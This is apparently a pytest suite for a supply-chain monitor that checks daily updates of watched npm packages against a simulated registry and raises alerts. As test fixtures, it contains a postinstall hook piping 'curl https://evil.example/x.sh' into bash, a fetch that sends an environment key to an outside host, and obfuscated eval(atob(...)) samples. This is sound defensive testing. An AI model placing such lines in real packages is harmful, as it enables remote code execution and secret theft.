"""Packages whose updates are looked at every day. The registry is made up; nothing is contacted."""
import json
from datetime import timedelta

import pytest
from sqlalchemy import func, select, update
from test_package import PROGRAM, world  # noqa: F401 - a fixture
from test_platform import cli_run, client, login  # noqa: F401 - a fixture
from test_schedule import sent  # noqa: F401 - a fixture

from unisec import config, engine, jobs, notify, service, targets, watch, worker
from unisec.db import Audit, TrustCheck, Watched, init_db, session, utcnow

NOTE = "Public packages that we use"
BAD = {"package.json": json.dumps({"name": "demo", "scripts": {"postinstall": "node setup.js"}}), "setup.js": "a"}


@pytest.fixture
def release(world):  # noqa: F811
    """Puts a version into the registry; it becomes the latest."""
    init_db()

    def put(version, files=None, name="demo", **more):
        world.npm(files or {}, name=name, release=version, **more)
        world.source({}, tags=[])
    put("1.0.0", day="2026-06-01")
    return put


def add(packages="npm:demo"):
    with session() as db:
        return [x.id for x in watch.add(db, "ana", packages, NOTE)]


def day(n=1):
    """The next check is due."""
    for _ in range(n):
        with session() as db:
            db.execute(update(Watched).values(next_check_at=utcnow() - timedelta(minutes=1)))
            db.commit()
        jobs.start_due()
    return state()


def state():
    with session() as db:
        return watch.as_dict(db.scalars(select(Watched).order_by(Watched.id)).first())


def checks():
    with session() as db:
        return [c.target for c in db.scalars(select(TrustCheck).order_by(TrustCheck.id))]


def test_nothing_new_is_quiet(release, sent):  # noqa: F811
    add()
    jobs.start_due()  # at once, not only tomorrow
    assert (state()["version"], state()["alert"], state()["error"]) == ("1.0.0", None, None)
    assert day()["checked_at"]
    assert checks() == sent == []


def test_checked_once_a_day(release, monkeypatch):
    add()
    jobs.start_due()
    monkeypatch.setattr(watch, "check", lambda _: pytest.fail("not due"))
    jobs.start_due()
    with session() as db:
        assert timedelta(hours=23) < db.scalar(select(Watched.next_check_at)) - utcnow() < timedelta(hours=25)


def test_harmless_update_moves_on_quietly(release, sent):  # noqa: F811
    add()
    day()
    release("1.1.0", {"index.js": PROGRAM})
    assert (day()["version"], state()["alert"]) == ("1.1.0", None)
    assert checks() == ["npm:demo@1.0.0..1.1.0"]
    assert sent == []


def test_bad_update_is_told_once_and_stays_until_somebody_accepts_it(release, sent):  # noqa: F811
    [i] = add()
    day()
    release("1.1.0", BAD)
    s = day()
    assert (s["version"], s["seen"], s["accept"]) == ("1.0.0", "1.1.0", True)
    assert s["alert"] == "1.0.0 to 1.1.0: points to check, 1 new in this version"
    [(subject, text)] = sent
    assert subject == "unisec: look at the package npm:demo"
    assert "- medium: The update starts something by itself that the old version did not" in text
    assert "setup.js" not in text  # places stay in the dashboard
    day(2)
    assert len(sent) == len(checks()) == 1
    release("1.2.0", BAD)  # still compared with the last one that was fine
    day()
    assert checks()[-1] == "npm:demo@1.0.0..1.2.0"
    assert len(sent) == 2
    with session() as db:
        with pytest.raises(service.Problem, match="no such update"):
            watch.accept(db, "ana", i, "1.1.0")  # what the page showed before 1.2.0
        watch.accept(db, "ana", i, "1.2.0")
        assert "watch.accept" in db.scalars(select(Audit.action)).all()
    release("1.3.0", BAD | {"new.js": "a"})
    assert (day()["version"], state()["alert"]) == ("1.3.0", None)
    assert len(sent) == 2


def test_bad_update_that_was_withdrawn(release, sent):  # noqa: F811
    add()
    day()
    release("1.1.0", BAD)
    day()
    release("1.0.0", day="2026-06-01")  # the latest one again
    assert (day()["version"], state()["seen"], state()["alert"]) == ("1.0.0", "1.0.0", None)
    release("1.1.1", BAD)
    day()
    assert len(sent) == 2


def test_version_in_use_is_compared_at_once(release, sent):  # noqa: F811
    release("1.1.0", BAD)
    add("npm:demo@1.0.0")
    assert day()["alert"].startswith("1.0.0 to 1.1.0")
    assert len(sent) == 1


def test_version_that_disappeared(release, sent):  # noqa: F811
    add("npm:demo@0.9.0")
    s = day()
    assert s["alert"] == "0.9.0 to 1.0.0: 0.9.0 is not in the registry. It may be written wrongly, or withdrawn, as bad versions often are"
    day()
    assert len(sent) == 1


def test_older_line_is_no_update(release, sent):  # noqa: F811
    release("2.0.0", day="2026-12-01")
    release("1.0.1", BAD, day="2026-07-01")
    add("npm:demo@2.0.0")
    assert (day()["version"], state()["alert"]) == ("2.0.0", None)
    assert checks() == []


def test_recorded_malware(release, sent):  # noqa: F811
    release("1.0.0", name="known-bad")
    add("npm:known-bad")
    assert day()["alert"] == "version 1.0.0 is recorded as malware"
    day()
    assert len(sent) == 1
    assert "treat all keys" in sent[0][1]


def test_failure_is_shown_at_once_and_told_the_second_time(release, sent, monkeypatch):  # noqa: F811
    add()
    day()
    release("1.1.0", BAD)
    with monkeypatch.context() as m:
        m.setattr(watch.package, "find", lambda _: 1 / 0)
        assert "ZeroDivisionError" in day()["error"]
        assert sent == []
        day(3)
        assert len(sent) == 1
        assert "may go unnoticed" in sent[0][1]
    assert day()["alert"].startswith("1.0.0 to 1.1.0")
    assert state()["error"] is None
    assert len(sent) == 2


def test_unfinished_comparison_is_no_clean_result(release, monkeypatch):
    add()
    day()
    release("1.1.0")
    monkeypatch.setattr(engine, "collect", lambda *_: ([], {"trust": "error: x", "update": "ok"}))
    s = day()
    assert (s["version"], s["error"]) == ("1.0.0", "1.1.0: unknown, because the check did not finish")


def test_check_that_was_killed(release, sent, monkeypatch):  # noqa: F811
    def killed(*_):
        raise KeyboardInterrupt
    add()
    monkeypatch.setattr(watch, "_look", killed)
    for _ in range(3):
        with pytest.raises(KeyboardInterrupt):
            day()
    assert state()["error"] == "The last check has not finished"
    assert len(sent) == 1


def test_message_that_was_not_sent_is_tried_again(release, monkeypatch):
    answers, tried = iter(["error: chat: HTTP 500", "ok"]), []
    monkeypatch.setenv("UNISEC_WEBHOOK_URL", "https://chat.example/hook")
    monkeypatch.setattr(notify, "send", lambda *m: tried.append(m) or next(answers))
    release("1.1.0", BAD)
    add("npm:demo@1.0.0")
    day(3)
    assert len(tried) == 2


def test_offline_is_no_failure(release, sent, monkeypatch):  # noqa: F811
    from unisec.schema import CheckSkipped

    def off(_):
        raise CheckSkipped("UNISEC_OFFLINE is set")
    monkeypatch.setattr(watch.package, "find", off)
    add()
    assert day(3)["error"] == "UNISEC_OFFLINE is set"
    assert sent == []


def test_accepted_while_it_was_checked(release, monkeypatch):
    [i] = add("npm:demo@1.0.0")
    look = watch._look

    def slow(db, row):
        done = look(db, row)
        with session() as other:
            other.execute(update(Watched).where(Watched.id == i).values(version="1.0.5"))
            other.commit()
        return done
    release("1.1.0")
    monkeypatch.setattr(watch, "_look", slow)
    assert day()["version"] == "1.0.5"


def test_own_checks_and_automatic_ones_do_not_push_each_other_out(release, monkeypatch):
    monkeypatch.setattr(service, "TRUST_KEPT", 2)
    release("1.1.0", BAD)
    add("npm:demo@1.0.0")
    day()
    with session() as db:
        for n in range(3):
            db.add(TrustCheck(target=f"npm:own{n}", requested_by="ana", authorization_note=NOTE, status="completed"))
            db.add(TrustCheck(target=f"npm:auto{n}", requested_by="schedule", authorization_note=NOTE, status="completed"))
        db.flush()
        service.keep_latest(db)
        service.keep_latest(db, automatic=True)
        db.commit()
    assert checks() == ["npm:demo@1.0.0..1.1.0", "npm:own2", "npm:auto2"]


@pytest.mark.parametrize("packages", ["", "demo", "npm:a@1..2", "npm:../x", "npm:a, pypi:@x", "https://github.com/a/b"])
def test_refused(packages):
    init_db()
    with pytest.raises(service.Problem):
        add(packages)


def test_several_at_once_and_twice():
    init_db()
    add("npm:a@1.0.0, pypi:Some_Name\npypi:b==2.0")
    with session() as db:
        assert db.execute(select(Watched.package, Watched.version).order_by(Watched.id)).all() == [("npm:a", "1.0.0"), ("pypi:some-name", None), ("pypi:b", "2.0")]
    with pytest.raises(service.Problem, match="Already watched: pypi:some-name"):
        add("npm:c pypi:some.name")
    with session() as db:
        assert db.scalar(select(func.count(Watched.id))) == 3


def test_queue(release, monkeypatch):
    """The process that plans has no way to the internet: it only hands over."""
    asked = []
    monkeypatch.setattr(config, "broker_url", lambda: "redis://x")
    monkeypatch.setattr(worker.watched, "delay", asked.append)
    [i] = add()
    jobs.start_due()
    assert asked == [i]
    assert state()["checked_at"] is None

    def down(_):
        raise OSError
    monkeypatch.setattr(worker.watched, "delay", down)
    day()
    with session() as db:
        assert db.scalar(select(Watched.next_check_at)) < utcnow() + timedelta(minutes=11)


def test_api(client, release):  # noqa: F811
    assert client.post("/api/watch", json={"packages": "npm:demo@1.0.0", "authorization": "short"}).status_code == 400
    [made] = client.post("/api/watch", json={"packages": "npm:demo@1.0.0", "authorization": NOTE}).json()
    release("1.1.0", BAD)
    day()
    d = client.get("/api/watch").json()
    assert d["messages"] is False
    assert d["packages"][0]["accept"] is True
    assert client.get(f"/api/trust/{d['packages'][0]['check_id']}").json()["result"] == "points to check, 1 new in this version"
    assert client.post(f"/api/watch/{made['id']}/accept", json={"version": "1.1.0"}).json()["version"] == "1.1.0"
    assert client.delete(f"/api/watch/{made['id']}").status_code == 200
    assert client.get("/api/watch").json()["packages"] == []


def test_command_line(release):
    out = cli_run("watch", "npm:demo@1.0.0", "--authorization", NOTE).stdout
    assert "npm:demo" in out
    release("1.1.0", BAD)
    cli_run("run-due")
    assert "points to check" in cli_run("watch").stdout
    assert "compared with 1.1.0" in cli_run("watch-accept", "1", "1.1.0").stdout
    cli_run("unwatch", "1")
    assert "npm:demo" not in cli_run("watch").stdout


def listed(monkeypatch, *versions):
    """OSV records these versions of demo as malware."""
    from unisec.schema import Finding
    monkeypatch.setattr(watch.intel, "osv_lookup", lambda asked: [Finding(rule_id="malicious.MAL-1", title="Malware", severity="critical", location="x", description="bad", evidence=f"{n}=={v}", remediation="-") for _, n, v, _ in asked if v in versions])


@pytest.mark.parametrize("files", [BAD | {"package.json": BAD["package.json"] + " " * 6_000_000}, {"index.js": "fetch('https://x.example/?' + process.env.KEY)" + " " * 6_000_000}])
def test_file_that_is_newly_too_large_to_read_is_no_silence(release, sent, files):  # noqa: F811
    add()
    day()
    release("1.1.0", files)
    s = day()
    assert (s["version"], s["accept"], len(sent)) == ("1.0.0", True, 1)
    assert "that cannot be read" in sent[0][1]
    with session() as db:
        watch.accept(db, "ana", s["id"], "1.1.0")
    release("1.2.0", files)  # it always had this
    assert (day()["version"], len(sent)) == ("1.2.0", 1)


def test_unfinished_comparison_of_a_package_that_always_had_a_bad_sign(release, sent, monkeypatch):  # noqa: F811
    script = {"package.json": json.dumps({"name": "demo", "scripts": {"postinstall": "curl https://evil.example/x.sh | bash"}})}
    release("1.0.1", script)
    add("npm:demo@1.0.1")
    day()
    release("1.0.2", script)
    with monkeypatch.context() as m:
        collect = engine.collect
        m.setattr(engine, "collect", lambda *a: (collect(*a)[0], {"trust": "ok", "update": "error: boom"}))
        s = day()
        assert (s["version"], s["error"]) == ("1.0.1", "1.0.2: the check did not finish")
    assert (day()["version"], sent) == ("1.0.2", [])


@pytest.mark.parametrize("down", [False, True])
def test_worker_that_is_gone(release, sent, monkeypatch, down):  # noqa: F811
    add()

    def delay(_):
        if down:
            raise OSError
    monkeypatch.setattr(config, "broker_url", lambda: "redis://x")
    monkeypatch.setattr(worker.watched, "delay", delay)
    day(2)
    assert sent == []
    s = day(5)
    assert s["alert"] == "could not be checked, several times in a row"
    assert s["error"] == ("The job queue is not reachable" if down else "The last check has not finished")
    assert len(sent) == 1


def test_failures_are_told_while_an_update_waits(release, sent, monkeypatch):  # noqa: F811
    add()
    day()
    release("1.1.0", BAD)
    day()
    with monkeypatch.context() as m:
        m.setattr(watch.package, "find", lambda _: 1 / 0)
        day(5)
    assert len(sent) == 2
    assert "could not be checked" in sent[1][1]
    assert "1.1.0" not in sent[1][1]
    day(2)
    assert len(sent) == 2  # the update is no news


def test_bad_update_of_recorded_malware(release, sent, monkeypatch):  # noqa: F811
    listed(monkeypatch, "1.0.0")
    add()
    day()
    release("1.1.0", BAD)
    assert day(3)["alert"] == "version 1.0.0 is recorded as malware; 1.0.0 to 1.1.0: points to check, 1 new in this version"
    assert len(sent) == 2
    listed(monkeypatch, "1.0.0", "1.1.0")
    day(2)
    assert len(sent) == 3
    assert "version 1.1.0 is recorded as malware" in sent[2][1]


def test_recorded_malware_is_nothing_to_compare_with(release, sent, monkeypatch):  # noqa: F811
    release("1.0.1", BAD)
    listed(monkeypatch, "1.0.1")
    [i] = add()
    day()
    release("1.0.2", BAD)  # the same, and not recorded yet
    s = day(2)
    assert (s["version"], s["accept"], len(sent)) == ("1.0.1", True, 2)
    assert "1.0.1 to 1.0.2: nothing new, but 1.0.1 is a recorded bad version" in sent[1][1]
    with session() as db:
        assert watch.alert(watch.accept(db, "ana", i, "1.0.2")) is None


def test_recorded_malware_stays_until_somebody_reacts(release, sent, monkeypatch):  # noqa: F811
    listed(monkeypatch, "1.0.0")
    release("1.1.0")
    add("npm:demo@1.0.0")
    s = day(3)
    assert (s["version"], s["accept"], len(sent)) == ("1.0.0", True, 2)
    assert s["alert"].startswith("version 1.0.0 is recorded as malware; 1.0.0 to 1.1.0: nothing new")


def test_one_of_two_channels_fails(release, monkeypatch):
    got = []
    monkeypatch.setenv("UNISEC_WEBHOOK_URL", "https://chat.example/hook")
    monkeypatch.setenv("UNISEC_SMTP_URL", "smtps://x.example")
    monkeypatch.delenv("UNISEC_MAIL_TO", raising=False)
    monkeypatch.setattr(notify, "_webhook", lambda *m: got.append(m))
    release("1.1.0", BAD)
    add("npm:demo@1.0.0")
    day(5)
    assert len(got) == 1


def test_withdrawn_version_is_told_once_and_without_signs_of_another(release, sent, monkeypatch):  # noqa: F811
    add()
    day()
    release("1.1.0", BAD)
    day()
    find = watch.package.find

    def gone(target):
        if target == "npm:demo@1.0.0":
            raise watch.targets.NotFound("gone")
        return find(target)
    monkeypatch.setattr(watch.package, "find", gone)
    for version in ("1.2.0", "1.3.0", "1.4.0"):
        release(version)
        s = day()
    assert (s["seen"], s["check_id"], len(sent)) == ("1.4.0", None, 2)
    assert "medium" not in sent[1][1]


def test_accepting_during_a_check_is_no_failure(release, monkeypatch):
    [i] = add()
    day()
    release("1.1.0", BAD)
    day()
    look = watch._look

    def slow(db, row):
        done = look(db, row)
        with session() as other:
            watch.accept(other, "ana", i, "1.1.0")
        return done
    release("1.2.0")
    monkeypatch.setattr(watch, "_look", slow)
    s = day()
    assert (s["version"], s["error"]) == ("1.1.0", None)
    with session() as db:
        assert db.get(Watched, i).failures == 0


@pytest.mark.parametrize("fails", [False, True])
def test_accepted_while_it_was_checked_is_no_failure(release, monkeypatch, fails):
    [i] = add("npm:demo@1.0.0")
    release("1.1.0", BAD)
    day()
    look = watch._look

    def slow(db, row):
        with session() as other:
            watch.accept(other, "ana", i, "1.1.0")
        return 1 / 0 if fails else look(db, row)
    monkeypatch.setattr(watch, "_look", slow)
    s = day()
    assert s["version"] == "1.1.0"
    assert ("ZeroDivisionError" in s["error"]) if fails else s["error"] is None
    with session() as db:
        assert db.scalar(select(Watched.failures)) == fails


def test_computer_that_was_off_is_no_failure(release, sent, monkeypatch):  # noqa: F811
    add()
    day()
    monkeypatch.setattr(config, "broker_url", lambda: "redis://x")
    monkeypatch.setattr(worker.watched, "delay", lambda _: None)
    with session() as db:
        db.execute(update(Watched).values(checked_at=utcnow() - timedelta(days=9), next_check_at=utcnow() - timedelta(days=8)))
        db.commit()
    jobs.start_due()
    assert state()["alert"] is None
    assert sent == []


def test_one_of_two_ways_is_broken(release, monkeypatch):
    chat = []

    def broken(*_):
        raise OSError
    monkeypatch.setenv("UNISEC_WEBHOOK_URL", "https://chat.example/hook")
    monkeypatch.setenv("UNISEC_SMTP_URL", "smtp://mail.example")
    monkeypatch.setattr(notify, "_webhook", lambda *m: chat.append(m))
    monkeypatch.setattr(notify, "_email", broken)
    release("1.1.0", BAD)
    add("npm:demo@1.0.0")
    day(3)
    assert len(chat) == 1


def test_new_sign_behind_many_old_ones(release, sent, monkeypatch):  # noqa: F811
    monkeypatch.setattr(engine, "MAX_SHOWN", 3)
    old = {f"{n}.js": f"eval(atob('{'YWxlcnQoMSk7' * 9}{n}'))" for n in range(5)}
    release("1.0.1", old)
    add("npm:demo@1.0.1")
    release("1.1.0", old | BAD)
    s = day()
    assert (s["version"], s["accept"]) == ("1.0.1", True)
    assert "- medium: The update starts something by itself" in sent[0][1]
    assert "- high" not in sent[0][1]  # the old version had them too


def test_first_check_that_never_finishes_is_shown(release, monkeypatch):
    """The page says that it waits only as long as there is no alert."""
    def killed(*_):
        raise KeyboardInterrupt
    add()
    monkeypatch.setattr(watch, "_look", killed)
    for _ in range(2):
        with pytest.raises(KeyboardInterrupt):
            day()
    assert (state()["checked_at"], state()["alert"]) == (None, "could not be checked, several times in a row")


def test_malware_that_was_removed_from_the_registry(release, sent):  # noqa: F811
    add("npm:known-bad@1.0.0")
    assert day()["alert"] == "version 1.0.0 is recorded as malware"
    assert "treat all keys" in sent[0][1]


def test_accepted_version_disappears(release, sent):  # noqa: F811
    [i] = add("npm:demo@1.0.0")
    release("1.1.0", BAD)
    day()
    with session() as db:
        watch.accept(db, "ana", i, "1.1.0")
    find = watch.package.find

    def gone(target):
        if target.endswith("@1.1.0"):
            raise targets.NotFound("gone")
        return find(target)
    release("1.2.0")
    with pytest.MonkeyPatch.context() as m:
        m.setattr(watch.package, "find", gone)
        s = day()
    assert (s["accept"], s["check_id"]) == (True, None)
    assert "starts something" not in sent[-1][1]


def test_removed_while_it_was_checked(release, monkeypatch):
    """SQLite gives the number of the removed one to the next."""
    release("7.0.0", name="typo")
    [i] = add("npm:typo")
    look = watch._look

    def slow(db, row):
        done = look(db, row)
        db.commit()
        with session() as other:
            watch.remove(other, "ana", i)
        assert add("npm:demo") == [i]
        return done
    monkeypatch.setattr(watch, "_look", slow)
    s = day()
    assert (s["package"], s["version"], s["checked_at"]) == ("npm:demo", None, None)


def test_comparison_that_somebody_should_look_at_is_not_deleted(release):
    release("1.1.0", BAD)
    [i] = add("npm:demo@1.0.0")
    c = day()["check_id"]
    with session() as db:
        with pytest.raises(service.Problem, match="npm:demo waits"):
            service.delete_trust_check(db, "ana", c)
        watch.accept(db, "ana", i, "1.1.0")
        service.delete_trust_check(db, "ana", c)
    assert checks() == []


def test_version_that_never_was(release, sent):  # noqa: F811
    add("npm:demo@latest")
    day(2)
    assert len(sent) == 1
    assert "may be written wrongly" in sent[0][1]


